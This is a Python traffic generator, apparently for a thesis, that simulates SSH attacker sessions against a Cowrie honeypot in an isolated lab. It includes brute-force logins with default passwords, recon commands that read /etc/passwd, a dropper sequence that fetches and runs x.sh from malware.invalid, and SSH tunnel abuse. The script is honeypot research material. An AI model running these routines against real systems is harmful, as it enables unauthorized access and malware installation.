"""Controlled lab traffic generator for the thesis honeypot.
It talks ONLY to the Cowrie container on an isolated Docker network and announces itself with the
SSH client banner 'SSH-2.0-ThesisLabSim_1.0'. This data is *simulated attacker behaviour in a lab*,
NOT real attacks: in the thesis call it 'controlled lab traffic' and never mix it with CyberLab results.
Session labels are computed later by the parser from what Cowrie actually logged, not from this script's intent."""
import os, random, socket, time
import paramiko

HOST = os.environ.get("TARGET", "cowrie")
PORT = int(os.environ.get("PORT", "2222"))
N = int(os.environ.get("SESSIONS", "300"))
BANNER = "SSH-2.0-ThesisLabSim_1.0"
random.seed(int(os.environ.get("SEED", "42")))

USERS = ["root", "admin", "ubuntu", "pi", "test", "oracle", "user"]
PASSWORDS = ["root", "123456", "password", "admin", "1234", "toor", "raspberry", "qwerty", "letmein"]
RECON = ["uname -a", "whoami", "id", "cat /proc/cpuinfo", "free -m", "ls -la /", "ps aux", "cat /etc/passwd", "ifconfig"]
DROP = ["cd /tmp", "wget http://malware.invalid/x.sh", "chmod +x x.sh", "./x.sh", "rm -f x.sh"]


def open_transport():
    sock = socket.create_connection((HOST, PORT), timeout=10)
    t = paramiko.Transport(sock)
    t.local_version = BANNER
    t.start_client(timeout=10)
    return t


def login(t, user, pw):
    try:
        t.auth_password(user, pw)
        return True
    except paramiko.AuthenticationException:
        return False


def run(t, cmd):
    ch = t.open_session(timeout=10)
    ch.settimeout(8)
    ch.exec_command(cmd)
    try:
        while ch.recv(4096):
            pass
    except Exception:
        pass
    ch.close()


def scan_only():
    s = socket.create_connection((HOST, PORT), timeout=10)
    try:
        s.recv(256)
    except Exception:
        pass
    s.close()


def brute_force():
    for _ in range(random.randint(4, 12)):
        t = open_transport()
        login(t, random.choice(USERS), random.choice(PASSWORDS))
        t.close()
        time.sleep(random.uniform(0.2, 1.0))


def credential_check():
    t = open_transport()
    login(t, "root", random.choice(PASSWORDS))
    time.sleep(random.uniform(0.5, 3))
    t.close()


def shell_recon():
    t = open_transport()
    if login(t, "root", random.choice(PASSWORDS)):
        run(t, "; ".join(random.sample(RECON, random.randint(3, 7))))
    t.close()


def malware_dropper():
    t = open_transport()
    if login(t, "root", random.choice(PASSWORDS)):
        run(t, "uname -a; " + "; ".join(DROP))
    t.close()


def tunnel_abuse():
    t = open_transport()
    if login(t, "root", random.choice(PASSWORDS)):
        try:
            ch = t.open_channel("direct-tcpip", ("example.invalid", 80), ("127.0.0.1", 0), timeout=10)
            ch.send(b"GET / HTTP/1.0\r\n\r\n")
            time.sleep(0.5)
            ch.close()
        except Exception as e:
            print("  tunnel refused:", e)
    t.close()


SCENARIOS = [(credential_check, 45), (scan_only, 10), (brute_force, 10),
             (shell_recon, 15), (malware_dropper, 10), (tunnel_abuse, 10)]

if __name__ == "__main__":
    funcs, weights = zip(*SCENARIOS)
    print(f"Lab traffic: {N} sessions -> {HOST}:{PORT}")
    for i in range(1, N + 1):
        f = random.choices(funcs, weights)[0]
        try:
            f()
            status = "ok"
        except Exception as e:
            status = f"error: {e}"
        print(f"[{i}/{N}] {f.__name__}: {status}")
        time.sleep(random.uniform(0.3, 2.0))
    print("DONE")
